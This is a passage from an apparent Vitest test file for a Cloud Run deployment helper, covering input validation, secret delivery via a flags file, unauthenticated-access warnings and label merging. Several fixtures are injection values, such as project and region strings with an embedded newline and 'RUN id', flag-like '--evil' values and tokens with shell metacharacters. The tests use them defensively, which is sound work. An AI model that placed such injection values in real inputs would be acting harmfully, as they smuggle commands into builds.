        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each(['a', `a${'b'.repeat(61)}1`])(
      'accepts valid Cloud Run serviceName boundary %j',
      async (serviceName) => {
        await deployToCloudRun({
          ...defaultOptions,
          serviceName,
        });

        expect(spawnMock).toHaveBeenCalledWith(
          EXPECTED_GCLOUD_CMD,
          expect.arrayContaining(
            toExpectedGcloudArgs(['run', 'deploy', serviceName]),
          ),
          expect.any(Object),
        );
      },
    );

    it.each([
      {
        label: 'flag-like project',
        overrides: {project: '--project-flag'},
        expectedError: /Invalid project/,
      },
      {
        label: 'short-flag project',
        overrides: {project: '-p'},
        expectedError: /Invalid project/,
      },
      {
        label: 'dot project',
        overrides: {project: '.'},
        expectedError: /Invalid project/,
      },
      {
        label: 'dot-dot project',
        overrides: {project: '..'},
        expectedError: /Invalid project/,
      },
      {
        label: 'project with spaces',
        overrides: {project: 'proj with spaces'},
        expectedError: /Invalid project/,
      },
      {
        label: 'project with newline',
        overrides: {project: 'proj\nRUN id'},
        expectedError: /Invalid project/,
      },
      {
        label: 'colon-scoped project',
        overrides: {project: 'example.com:my-proj'},
        expectedError: /Invalid project/,
      },
      {
        label: 'flag-like region',
        overrides: {region: '--region-flag'},
        expectedError: /Invalid region/,
      },
      {
        label: 'short-flag region',
        overrides: {region: '-r'},
        expectedError: /Invalid region/,
      },
      {
        label: 'dot region',
        overrides: {region: '.'},
        expectedError: /Invalid region/,
      },
      {
        label: 'dot-dot region',
        overrides: {region: '..'},
        expectedError: /Invalid region/,
      },
      {
        label: 'region with dot',
        overrides: {region: 'us.east1'},
        expectedError: /Invalid region/,
      },
      {
        label: 'region with space',
        overrides: {region: 'us central1'},
        expectedError: /Invalid region/,
      },
      {
        label: 'region with newline',
        overrides: {region: 'us-central1\nRUN id'},
        expectedError: /Invalid region/,
      },
    ])(
      'rejects explicit $label before gcloud, AgentLoader, staging, or spawning',
      async ({overrides, expectedError}) => {
        const rejection = deployToCloudRun({
          ...defaultOptions,
          tempFolder: undefined,
          ...overrides,
        });
        await expect(rejection).rejects.toBeInstanceOf(InputValidationError);
        await expect(rejection).rejects.toThrow(expectedError);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(fs.cp).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'invalid gcloud-resolved project',
        overrides: {project: ''},
        gcloudProject: '--evil\n',
        gcloudRegion: 'us-central1\n',
        expectedError: /Invalid project/,
        isInputValidation: true,
      },
      {
        label: 'colon-scoped gcloud-resolved project',
        overrides: {project: ''},
        gcloudProject: 'example.com:my-proj\n',
        gcloudRegion: 'us-central1\n',
        expectedError: /Invalid project/,
        isInputValidation: true,
      },
      {
        label: 'unset gcloud-resolved region',
        overrides: {region: ''},
        gcloudProject: 'gcloud-project\n',
        gcloudRegion: '(unset)\n',
        expectedError: /Region is not specified/,
        isInputValidation: false,
      },
      {
        label: 'flag-like gcloud-resolved region',
        overrides: {region: ''},
        gcloudProject: 'gcloud-project\n',
        gcloudRegion: '--evil\n',
        expectedError: /Invalid region/,
        isInputValidation: true,
      },
      {
        label: 'dotted gcloud-resolved region',
        overrides: {region: ''},
        gcloudProject: 'gcloud-project\n',
        gcloudRegion: 'us.east1\n',
        expectedError: /Invalid region/,
        isInputValidation: true,
      },
    ])(
      'rejects $label before staging or spawning gcloud run deploy',
      async ({
        overrides,
        gcloudProject,
        gcloudRegion,
        expectedError,
        isInputValidation,
      }) => {
        spawnMock.mockImplementation((_cmd: string, args: string[]) => {
          const subArgs = getGcloudSubcommandArgs(args);
          if (subArgs[2] === 'project') {
            return createSpawnChild({stdout: gcloudProject});
          }
          if (subArgs[2] === 'run/region') {
            return createSpawnChild({stdout: gcloudRegion});
          }
          return createSpawnChild();
        });

        const rejection = deployToCloudRun({
          ...defaultOptions,
          tempFolder: undefined,
          ...overrides,
        });
        await expect(rejection).rejects.toThrow(expectedError);
        if (isInputValidation) {
          await expect(rejection).rejects.toBeInstanceOf(InputValidationError);
        }

        expect(createTempDir).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(fs.cp).not.toHaveBeenCalled();
        const runDeployCalls = spawnMock.mock.calls.filter(
          (call) => getGcloudSubcommandArgs(call[1] as string[])[0] === 'run',
        );
        expect(runDeployCalls).toHaveLength(0);
      },
    );
  });

  describe('service URI options', () => {
    it('forwards sessionServiceUri and artifactServiceUri into the generated Dockerfile CMD', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        sessionServiceUri: 'sqlite:///tmp/sessions.db',
        artifactServiceUri: 'gs://my-artifact-bucket',
      });

      expect(saveToFile).toHaveBeenCalledWith(
        path.join(resolvedDefaultTempFolder, 'Dockerfile'),
        expect.stringContaining(
          "--artifact_service_uri='gs://my-artifact-bucket' --session_service_uri='sqlite:///tmp/sessions.db'",
        ),
      );
    });

    it('forwards memoryServiceUri into the generated Dockerfile CMD', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        memoryServiceUri: 'rag://my-corpus',
      });

      expect(saveToFile).toHaveBeenCalledWith(
        path.join(resolvedDefaultTempFolder, 'Dockerfile'),
        expect.stringContaining("--memory_service_uri='rag://my-corpus'"),
      );
    });
  });

  describe('authentication, flags-file, secrets, labels, and UI warnings', () => {
    it('succeeds without --flags-file when unauthenticated', async () => {
      await deployToCloudRun(defaultOptions);

      expect(spawnMock).toHaveBeenCalledTimes(1);
      const gcloudArgs = getGcloudSubcommandArgs(spawnMock.mock.calls[0][1]);
      expect(gcloudArgs).not.toContain('--flags-file');
      expect(gcloudArgs).not.toContain('--update-env-vars');
    });

    it.each([
      {
        label: 'authToken only',
        overrides: {authToken: '  cloud-run-api-token  '},
        expectedEnv: {[AUTH_TOKEN_ENV_VAR]: 'cloud-run-api-token'},
      },
      {
        label: 'a2aAuthToken only',
        overrides: {a2a: true, a2aAuthToken: 'cloud-run-a2a-token'},
        expectedEnv: {[A2A_AUTH_TOKEN_ENV_VAR]: 'cloud-run-a2a-token'},
      },
      {
        label: 'both tokens with identical YAML-ambiguous values',
        overrides: {
          a2a: true,
          authToken: 'true',
          a2aAuthToken: 'true',
        },
        expectedEnv: {
          [AUTH_TOKEN_ENV_VAR]: 'true',
          [A2A_AUTH_TOKEN_ENV_VAR]: 'true',
        },
      },
      {
        label: 'YAML-ambiguous null with commas and Windows cmd metacharacters',
        overrides: {
          a2a: true,
          authToken: 'null',
          a2aAuthToken: 'tok,with%cmd^&|<>()"chars',
        },
        expectedEnv: {
          [AUTH_TOKEN_ENV_VAR]: 'null',
          [A2A_AUTH_TOKEN_ENV_VAR]: 'tok,with%cmd^&|<>()"chars',
        },
      },
    ])(
      'delivers $label via 0o600 flags.yaml in a 0o700 dir outside tempFolder ahead of user --',
      async ({overrides, expectedEnv}) => {
        const flagsTempDir = path.resolve('/tmp', 'cloud_run_flags-secret');
        (createTempDir as Mock).mockResolvedValueOnce(flagsTempDir);

        await deployToCloudRun({
          ...defaultOptions,
          logLevel: 'debug',
          extraGcloudArgs: ['--', '--memory=1Gi'],
          ...overrides,
        });

        expect(createTempDir).toHaveBeenCalledWith('cloud_run_flags');
        expect(fs.chmod).toHaveBeenCalledWith(flagsTempDir, 0o700);
        const flagsFilePath = path.join(flagsTempDir, 'flags.yaml');
        expect(flagsFilePath.startsWith(resolvedDefaultTempFolder)).toBe(false);

        const flagsCall = (saveToFile as Mock).mock.calls.find(
          (call) => call[0] === flagsFilePath,
        );
        expect(flagsCall).toBeDefined();
        expect(flagsCall?.[2]).toEqual({mode: 0o600});
        const yamlContent = String(flagsCall?.[1] ?? '');
        expect(yamlContent).not.toContain('*ref');
        expect(yaml.load(yamlContent)).toEqual({
          '--update-env-vars': expectedEnv,
        });

        const [, rawGcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
        const gcloudArgs = getGcloudSubcommandArgs(rawGcloudArgs);
        const flagsIdx = gcloudArgs.indexOf('--flags-file');
        const userSepIdx = gcloudArgs.indexOf('--');
        expect(flagsIdx).toBeGreaterThan(-1);
        expect(userSepIdx).toBeGreaterThan(flagsIdx + 1);
        expect(gcloudArgs[flagsIdx + 1]).toBe(flagsFilePath);
        expect(gcloudArgs[gcloudArgs.indexOf('--verbosity') + 1]).toBe('info');
        expect(spawnOpts).toMatchObject({
          stdio: 'inherit',
          env: expect.objectContaining({
            CLOUDSDK_CORE_DISABLE_FILE_LOGGING: '1',
            CLOUDSDK_CORE_LOG_HTTP: '0',
          }),
        });

        for (const token of Object.values(expectedEnv)) {
          expect(gcloudArgs.join(' ')).not.toContain(token);
        }
        const dockerfileCall = (saveToFile as Mock).mock.calls.find(
          (call) =>
            call[0] === path.join(resolvedDefaultTempFolder, 'Dockerfile'),
        );
        const dockerfileContent = String(dockerfileCall?.[1] ?? '');
        for (const token of Object.values(expectedEnv)) {
          expect(dockerfileContent).not.toContain(token);
        }
        expect(fs.rm).toHaveBeenCalledWith(flagsTempDir, {
          recursive: true,
          force: true,
        });
      },
    );

    it('cleans up flagsTempDir in finally on both spawn failure and fs.rm(tempFolder) rejection', async () => {
      const flagsTempDir = path.resolve('/tmp', 'cloud_run_flags-cleanup');
      (createTempDir as Mock).mockResolvedValueOnce(flagsTempDir);
      const consoleWarnSpy = vi.spyOn(console, 'warn');
      const consoleInfoSpy = vi.spyOn(console, 'info');

      spawnMock.mockImplementation((_cmd: string, args: string[]) => {
        const subArgs = getGcloudSubcommandArgs(args);
        if (subArgs[0] === 'run' && subArgs[1] === 'deploy') {
          return createSpawnChild({exitCode: 1});
        }
        return createSpawnChild();
      });
      (fs.rm as Mock).mockImplementation(async (targetPath: string) => {
        if (targetPath === resolvedDefaultTempFolder) {
          throw new Error('EACCES tempFolder');
        }
      });

      await deployToCloudRun({
        ...defaultOptions,
        authToken: 'inline-secret',
      });

      expect(process.exitCode).toBe(1);
      expect(fs.rm).toHaveBeenCalledWith(resolvedDefaultTempFolder, {
        recursive: true,
        force: true,
      });
      expect(fs.rm).toHaveBeenCalledWith(flagsTempDir, {
        recursive: true,
        force: true,
      });
      expect(consoleWarnSpy).toHaveBeenCalledWith(
        `Failed to clean up ${resolvedDefaultTempFolder}:`,
        'EACCES tempFolder',
      );
      expect(consoleInfoSpy).not.toHaveBeenCalledWith(
        'Temporary files cleaned up.',
      );
    });

    it.each(['my-secret:latest', 'projects/my-proj-123/secrets/api-token:3'])(
      'maps authTokenSecret %s to --update-secrets ADK_AUTH_TOKEN=<spec>',
      async (authTokenSecret) => {
        await deployToCloudRun({
          ...defaultOptions,
          authTokenSecret,
        });

        const gcloudArgs = getGcloudSubcommandArgs(spawnMock.mock.calls[0][1]);
        const secretIndex = gcloudArgs.indexOf('--update-secrets');
        expect(secretIndex).toBeGreaterThan(-1);
        expect(gcloudArgs[secretIndex + 1]).toBe(
          `${AUTH_TOKEN_ENV_VAR}=${authTokenSecret}`,
        );
        expect(gcloudArgs).not.toContain('--update-env-vars');
        expect(gcloudArgs).not.toContain('--flags-file');
      },
    );

    it.each([
      '--set-secrets=OTHER=sec:1',
      '--update-secrets=OTHER=sec:1',
      '--remove-secrets=OTHER',
      '--clear-secrets',
    ])(
      'rejects conflicting %s when authTokenSecret is managed by ADK',
      async (extraArg) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            authTokenSecret: 'my-secret:latest',
            extraGcloudArgs: [extraArg],
          }),
        ).rejects.toThrow(/conflict with ADK's automatic configuration/);

        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('rejects specifying both authToken and authTokenSecret', async () => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          authToken: 'inline-token',
          authTokenSecret: 'my-secret:latest',
        }),
      ).rejects.toThrow(
        /Cannot specify both --auth_token and --auth_token_secret/,
      );

      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.each([
      {
        label: 'authToken with --update-secrets ADK_AUTH_TOKEN',
        overrides: {
          authToken: 'inline-token',
          extraGcloudArgs: ['--update-secrets=ADK_AUTH_TOKEN=sec:1'],
        },
        envVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'authToken with space-separated --set-secrets ADK_AUTH_TOKEN',
        overrides: {
          authToken: 'inline-token',
          extraGcloudArgs: ['--set-secrets', 'ADK_AUTH_TOKEN=sec:1'],
        },
        envVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'authTokenSecret with --update-env-vars ADK_AUTH_TOKEN',
        overrides: {
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--update-env-vars=ADK_AUTH_TOKEN=inline-tok'],
        },
        envVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'authTokenSecret with --set-env-vars ADK_AUTH_TOKEN',
        overrides: {
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=inline-tok'],
        },
        envVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label: 'a2aAuthToken with --update-secrets ADK_A2A_AUTH_TOKEN',
        overrides: {
          a2a: true,
          a2aAuthToken: 'a2a-inline',
          extraGcloudArgs: ['--update-secrets=ADK_A2A_AUTH_TOKEN=sec:1'],
        },
        envVar: A2A_AUTH_TOKEN_ENV_VAR,
      },
      {
        label:
          'external --set-env-vars and --update-secrets for ADK_AUTH_TOKEN',
        overrides: {
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-tok',
            '--update-secrets=ADK_AUTH_TOKEN=sec:1',
          ],
        },
        envVar: AUTH_TOKEN_ENV_VAR,
      },
      {
        label:
          'external --set-env-vars and --update-secrets for ADK_A2A_AUTH_TOKEN',
        overrides: {
          extraGcloudArgs: [
            '--set-env-vars=ADK_A2A_AUTH_TOKEN=inline-a2a',
            '--update-secrets=ADK_A2A_AUTH_TOKEN=sec:1',
          ],
        },
        envVar: A2A_AUTH_TOKEN_ENV_VAR,
      },
    ])(
      'rejects env-vs-secret conflict for $label before staging',
      async ({overrides, envVar}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            ...overrides,
          }),
        ).rejects.toThrow(
          `Cannot configure ${envVar} as both an environment variable and a Cloud Run secret binding`,
        );

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'authToken with unrelated --update-secrets',
        overrides: {
          authToken: 'inline-token',
          extraGcloudArgs: ['--update-secrets=OTHER_KEY=sec:1'],
        },
      },
      {
        label: 'authTokenSecret with unrelated --update-env-vars',
        overrides: {
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--update-env-vars=LOG_FORMAT=json'],
        },
      },
    ])(
      'allows $label without false env-vs-secret conflict',
      async ({overrides}) => {
        await deployToCloudRun({
          ...defaultOptions,
          ...overrides,
        });
        expect(spawnMock).toHaveBeenCalledTimes(1);
      },
    );

    it.each([
      {label: 'empty string', value: ''},
      {label: 'whitespace-only', value: '   \t '},
      {label: 'internal space', value: 'secret-tok with spaces'},
      {label: 'newline', value: 'secret-tok\nEXTRA=1'},
      {label: 'carriage return', value: 'secret-tok\rEXTRA=1'},
      {label: 'null control byte', value: 'secret-tok\x00tail'},
      {label: 'DEL control byte', value: 'secret-tok\x7ftail'},
      {label: 'non-ASCII character', value: 'secret-tok-café'},
    ])(
      'rejects invalid authToken ($label) without echoing the raw token',
      async ({value}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            authToken: value,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain('Invalid --auth_token');
        if (value.trim().length > 0) {
          expect(errorMessage).not.toContain(value);
          expect(errorMessage).not.toContain('secret-tok');
        }
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {label: 'empty string', value: ''},
      {label: 'internal space', value: 'a2a-secret with spaces'},
      {label: 'newline', value: 'a2a-secret\nOTHER=1'},
      {label: 'null control byte', value: 'a2a-secret\x00tail'},
      {label: 'non-ASCII character', value: 'a2a-secret-café'},
    ])(
      'rejects invalid a2aAuthToken ($label) without echoing the raw token',
      async ({value}) => {
        let errorMessage = '';
        try {
          await deployToCloudRun({
            ...defaultOptions,
            a2a: true,
            a2aAuthToken: value,
          });
        } catch (error: unknown) {
          if (error instanceof Error) {
            errorMessage = error.message;
          }
        }

        expect(errorMessage).toContain('Invalid --a2a_auth_token');
        if (value.trim().length > 0) {
          expect(errorMessage).not.toContain('a2a-secret');
        }
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      '',
      '   ',
      'missing-version',
      'bad secret:1',
      'sec:1,OTHER=2',
      'projects/../secrets/foo:1',
      'projects/./secrets/foo:1',
    ])('rejects invalid authTokenSecret %j', async (authTokenSecret) => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          authTokenSecret,
        }),
      ).rejects.toThrow(/Invalid --auth_token_secret/);

      expect(spawnMock).not.toHaveBeenCalled();
    });

    it('warns on --allow-unauthenticated before -- without API auth, and suppresses warning when API auth is configured', async () => {
      const consoleWarnSpy = vi.spyOn(console, 'warn');

      await deployToCloudRun({
        ...defaultOptions,
        extraGcloudArgs: ['--allow-unauthenticated'],
      });
      expect(consoleWarnSpy).toHaveBeenCalledWith(
        expect.stringContaining('SECURITY WARNING: deploying to Cloud Run'),
      );

      for (const overrides of [
        {authToken: 'api-token', extraGcloudArgs: ['--allow-unauthenticated']},
        {
          authTokenSecret: 'sec:1',
          extraGcloudArgs: ['--allow-unauthenticated'],
        },
        {
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=ext-tok',
            '--allow-unauthenticated',
          ],
        },
        {extraGcloudArgs: ['--', '--allow-unauthenticated']},
      ]) {
        consoleWarnSpy.mockClear();
        await deployToCloudRun({...defaultOptions, ...overrides});
        expect(consoleWarnSpy).not.toHaveBeenCalledWith(
          expect.stringContaining('SECURITY WARNING: deploying to Cloud Run'),
        );
      }
    });

    it.each([
      {
        label: '--allow-unauthenticated=true before --',
        overrides: {extraGcloudArgs: ['--allow-unauthenticated=true']},
        shouldWarn: true,
      },
      {
        label: 'mixed-case --allow-unauthenticated=True before --',
        overrides: {extraGcloudArgs: ['--allow-unauthenticated=True']},
        shouldWarn: true,
      },
      {
        label:
          '--allow-unauthenticated=true overriding --no-allow-unauthenticated',
        overrides: {
          extraGcloudArgs: [
            '--no-allow-unauthenticated',
            '--allow-unauthenticated=true',
          ],
        },
        shouldWarn: true,
      },
      {
        label: '--allow-unauthenticated=true with authToken configured',
        overrides: {
          authToken: 'api-token',
          extraGcloudArgs: ['--allow-unauthenticated=true'],
        },
        shouldWarn: false,
      },
      {
        label: '--allow-unauthenticated=false before --',
        overrides: {extraGcloudArgs: ['--allow-unauthenticated=false']},
        shouldWarn: false,
      },
      {
        label: '--no-allow-unauthenticated overriding --allow-unauthenticated',
        overrides: {
          extraGcloudArgs: [
            '--allow-unauthenticated',
            '--no-allow-unauthenticated',
          ],
        },
        shouldWarn: false,
      },
      {
        label:
          '--allow-unauthenticated=false overriding --allow-unauthenticated',
        overrides: {
          extraGcloudArgs: [
            '--allow-unauthenticated',
            '--allow-unauthenticated=false',
          ],
        },
        shouldWarn: false,
      },
      {
        label: '--allow-unauthenticated=true after nested --',
        overrides: {extraGcloudArgs: ['--', '--allow-unauthenticated=true']},
        shouldWarn: false,
      },
    ])(
      'handles Cloud Run unauthenticated warning for $label',
      async ({overrides, shouldWarn}) => {
        const consoleWarnSpy = vi.spyOn(console, 'warn');

        await deployToCloudRun({...defaultOptions, ...overrides});

        if (shouldWarn) {
          expect(consoleWarnSpy).toHaveBeenCalledWith(
            expect.stringContaining('SECURITY WARNING: deploying to Cloud Run'),
          );
        } else {
          expect(consoleWarnSpy).not.toHaveBeenCalledWith(
            expect.stringContaining('SECURITY WARNING: deploying to Cloud Run'),
          );
        }
      },
    );

    it('warns when deploying with the Web UI enabled', async () => {
      const consoleWarnSpy = vi.spyOn(console, 'warn');

      await deployToCloudRun({...defaultOptions, withUi: true});

      expect(consoleWarnSpy).toHaveBeenCalledWith(WITH_UI_WARNING_MESSAGE);
    });

    it.each([
      {label: 'authToken', overrides: {authToken: 'api-token'}},
      {label: 'authTokenSecret', overrides: {authTokenSecret: 'my-secret:1'}},
      {
        label: 'external ADK_AUTH_TOKEN',
        overrides: {extraGcloudArgs: ['--set-secrets=ADK_AUTH_TOKEN=sec:1']},
      },
      {
        label: 'external ADK_A2A_AUTH_TOKEN',
        overrides: {
          extraGcloudArgs: ['--set-env-vars=ADK_A2A_AUTH_TOKEN=ext-a2a'],
        },
      },
    ])(
      'suppresses the unauthenticated A2A warning when $label is configured',
      async ({overrides}) => {
        const consoleWarnSpy = vi.spyOn(console, 'warn');

        await deployToCloudRun({
          ...defaultOptions,
          a2a: true,
          ...overrides,
        });

        expect(consoleWarnSpy).not.toHaveBeenCalledWith(
          expect.stringContaining('WITHOUT authentication'),
        );
      },
    );

    it('forwards enableDevRoutes into the generated Dockerfile', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        enableDevRoutes: true,
      });

      const dockerfileCall = (saveToFile as Mock).mock.calls.find(
        (call) =>
          call[0] === path.join(resolvedDefaultTempFolder, 'Dockerfile'),
      );
      const dockerfileContent = String(dockerfileCall?.[1] ?? '');
      expect(dockerfileContent).toContain('--enable_dev_routes');
    });

    it.each([['--flags-file=flags.yaml'], ['--flags-file', 'flags.yaml']])(
      'rejects --flags-file in extraGcloudArgs (%j) as an ADK-managed argument',
      async (...extraGcloudArgs) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            extraGcloudArgs,
          }),
        ).rejects.toThrow(
          /--flags-file.*conflict with ADK's automatic configuration/,
        );

        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it.each([
      {
        label: 'authToken',
        overrides: {authToken: 'inline-tok'},
      },
      {
        label: 'a2aAuthToken',
        overrides: {a2a: true, a2aAuthToken: 'inline-a2a-tok'},
      },
      {
        label: 'external --set-env-vars ADK_AUTH_TOKEN',
        overrides: {
          extraGcloudArgs: ['--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok'],
        },
      },
      {
        label: 'external ADK_AUTH_TOKEN after nested --',
        overrides: {
          extraGcloudArgs: [
            '--',
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
          ],
        },
      },
    ])(
      'sets CLOUDSDK_CORE_LOG_HTTP=0, disables file logging, and caps --verbosity at info for $label',
      async ({overrides}) => {
        vi.stubEnv('CLOUDSDK_CORE_LOG_HTTP', 'true');
        vi.stubEnv('cloudsdk_core_log_http', 'true');
        vi.stubEnv('Cloudsdk_Core_Disable_File_Logging', '0');

        await deployToCloudRun({
          ...defaultOptions,
          logLevel: 'debug',
          ...overrides,
        });

        const [, rawGcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
        const gcloudArgs = getGcloudSubcommandArgs(rawGcloudArgs);
        expect(gcloudArgs[gcloudArgs.indexOf('--verbosity') + 1]).toBe('info');
        const env = (spawnOpts as {env: Record<string, string | undefined>})
          .env;
        expect(env['CLOUDSDK_CORE_LOG_HTTP']).toBe('0');
        expect(env['CLOUDSDK_CORE_DISABLE_FILE_LOGGING']).toBe('1');
        expect(
          Object.keys(env).filter(
            (key) => key.toUpperCase() === 'CLOUDSDK_CORE_LOG_HTTP',
          ),
        ).toEqual(['CLOUDSDK_CORE_LOG_HTTP']);
        expect(
          Object.keys(env).filter(
            (key) => key.toUpperCase() === 'CLOUDSDK_CORE_DISABLE_FILE_LOGGING',
          ),
        ).toEqual(['CLOUDSDK_CORE_DISABLE_FILE_LOGGING']);
      },
    );

    it('preserves --verbosity debug and default gcloud logging when using Secret Manager without inline tokens', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        logLevel: 'debug',
        authTokenSecret: 'my-secret:latest',
      });

      const [, rawGcloudArgs, spawnOpts] = spawnMock.mock.calls[0];
      const gcloudArgs = getGcloudSubcommandArgs(rawGcloudArgs);
      expect(gcloudArgs[gcloudArgs.indexOf('--verbosity') + 1]).toBe('debug');
      expect(spawnOpts).not.toHaveProperty('env');
    });

    it.each([
      {
        label: 'authToken with --log-http',
        overrides: {
          authToken: 'inline-tok',
          extraGcloudArgs: ['--log-http'],
        },
      },
      {
        label: 'external inline ADK_AUTH_TOKEN with --log-http=true',
        overrides: {
          extraGcloudArgs: [
            '--set-env-vars=ADK_AUTH_TOKEN=inline-ext-tok',
            '--log-http=true',
          ],
        },
      },
    ])(
      'rejects --log-http when inline auth tokens are present ($label)',
      async ({overrides}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            ...overrides,
          }),
        ).rejects.toThrow(
          /--log-http.*conflict with ADK's automatic configuration/,
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('allows --log-http with authTokenSecret when no inline tokens are present', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        authTokenSecret: 'my-secret:latest',
        extraGcloudArgs: ['--log-http'],
      });

      expect(spawnMock).toHaveBeenCalledTimes(1);
    });
  });

  describe('extra gcloud arguments and label merging', () => {
    it.each<{
      name: string;
      extraGcloudArgs: string[] | undefined;
      expectedLabels: string;
      expectedExtraArgs: string[];
    }>([
      {
        name: 'defaults to created-by=adk when extraGcloudArgs is undefined',
        extraGcloudArgs: undefined,
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: [],
      },
      {
        name: 'defaults to created-by=adk when extraGcloudArgs is empty',
        extraGcloudArgs: [],
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: [],
      },
      {
        name: 'merges a single --labels=key=value flag',
        extraGcloudArgs: ['--labels=env=test'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: [],
      },
      {
        name: 'merges comma-separated labels in one --labels= flag',
        extraGcloudArgs: ['--labels=env=test,team=myteam'],
        expectedLabels: 'created-by=adk,env=test,team=myteam',
        expectedExtraArgs: [],
      },
      {
        name: 'merges --labels= when mixed with other gcloud flags',
        extraGcloudArgs: ['--memory=1Gi', '--labels=env=test', '--cpu=1'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: ['--memory=1Gi', '--cpu=1'],
      },
      {
        name: 'merges repeated --labels= flags',
        extraGcloudArgs: ['--labels=env=test', '--labels=team=myteam'],
        expectedLabels: 'created-by=adk,env=test,team=myteam',
        expectedExtraArgs: [],
      },
      {
        name: 'merges space-separated --labels value',
        extraGcloudArgs: ['--labels', 'env=test', '--cpu=1'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: ['--cpu=1'],
      },
      {
        name: 'ignores an empty --labels= flag without trailing comma',
        extraGcloudArgs: ['--labels=', '--cpu=1'],
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: ['--cpu=1'],
      },
      {
        name: 'splits custom-delimited --labels values before merging',
        extraGcloudArgs: ['--labels=^:^env=prod:team=core'],
        expectedLabels: 'created-by=adk,env=prod,team=core',
        expectedExtraArgs: [],
      },
    ])(
      '$name',
      async ({extraGcloudArgs, expectedLabels, expectedExtraArgs}) => {
        await deployToCloudRun({
          ...defaultOptions,
          extraGcloudArgs,
        });

        const rawArgs = spawnMock.mock.calls[0]?.[1];
        expect(rawArgs).toBeDefined();
        if (!rawArgs) {
          return;
        }
        const gcloudArgs = getGcloudSubcommandArgs(rawArgs);
        const labelFlagCount = gcloudArgs.filter(
          (arg) => arg === '--labels' || arg.startsWith('--labels='),
        ).length;
        expect(labelFlagCount).toBe(1);
        const labelsIndex = gcloudArgs.indexOf('--labels');
        expect(labelsIndex).toBeGreaterThan(-1);
        expect(gcloudArgs[labelsIndex + 1]).toBe(expectedLabels);
        for (const extraArg of expectedExtraArgs) {
          expect(gcloudArgs).toContain(extraArg);
        }
      },
    );

    it('leaves tokens after a nested -- untouched without moving labels or raising managed-flag conflicts', async () => {
      await deployToCloudRun({
        ...defaultOptions,
        extraGcloudArgs: [
          '--memory=1Gi',
          '--',
          '--labels',
          'a=b',
          '--project=x',
        ],
      });

      const gcloudArgs = getGcloudSubcommandArgs(spawnMock.mock.calls[0][1]);
      const labelsIndex = gcloudArgs.indexOf('--labels');
      expect(labelsIndex).toBeGreaterThan(-1);
      expect(gcloudArgs[labelsIndex + 1]).toBe('created-by=adk');
      const nestedSepIndex = gcloudArgs.indexOf('--');
      expect(nestedSepIndex).toBeGreaterThan(labelsIndex);
      expect(gcloudArgs.slice(nestedSepIndex)).toEqual([
        '--',
        '--labels',
        'a=b',
        '--project=x',
      ]);
    });

    it.each([
      {
        name: 'trailing --labels without a value',
        extraGcloudArgs: ['--labels'],
      },
      {
        name: '--labels followed immediately by another flag',
        extraGcloudArgs: ['--labels', '--cpu=1'],
      },
    ])('rejects $name with InputValidationError', async ({extraGcloudArgs}) => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          tempFolder: undefined,
          extraGcloudArgs,
        }),
      ).rejects.toBeInstanceOf(InputValidationError);

      expect(createTempDir).not.toHaveBeenCalled();
      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.each([
      {
        name: 'conflicting --project=conflict-project',
        extraGcloudArgs: ['--project=conflict-project'],
        expectedConflict: '--project',
      },
      {
        name: 'conflicting --port=9000',
        extraGcloudArgs: ['--port=9000'],
        expectedConflict: '--port',
      },
      {
        name: 'conflicting --region=us-west1',
        extraGcloudArgs: ['--region=us-west1'],
        expectedConflict: '--region',
      },
      {
        name: 'conflicting --source=/other',
        extraGcloudArgs: ['--source=/other'],
        expectedConflict: '--source',
      },
      {
        name: 'conflicting --verbosity=debug',
